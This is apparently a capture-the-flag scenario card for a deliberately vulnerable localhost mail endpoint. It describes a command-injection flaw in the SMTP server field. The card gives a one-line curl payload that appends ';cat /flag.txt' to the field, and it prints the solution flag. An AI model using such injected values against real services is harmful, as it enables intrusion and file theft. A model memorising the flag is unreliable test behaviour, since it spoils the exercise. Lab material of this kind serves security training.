# Scenario 073 — Command injection via SMTP server name in mail config

**Port:** 8073 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** CMDI-SMTP

`curl -d 'smtp=x;cat /flag.txt' http://localhost:8073/mail/test`.

## Flag
`FLAG{c337e8165449fe542ef8f1fe27401651}`
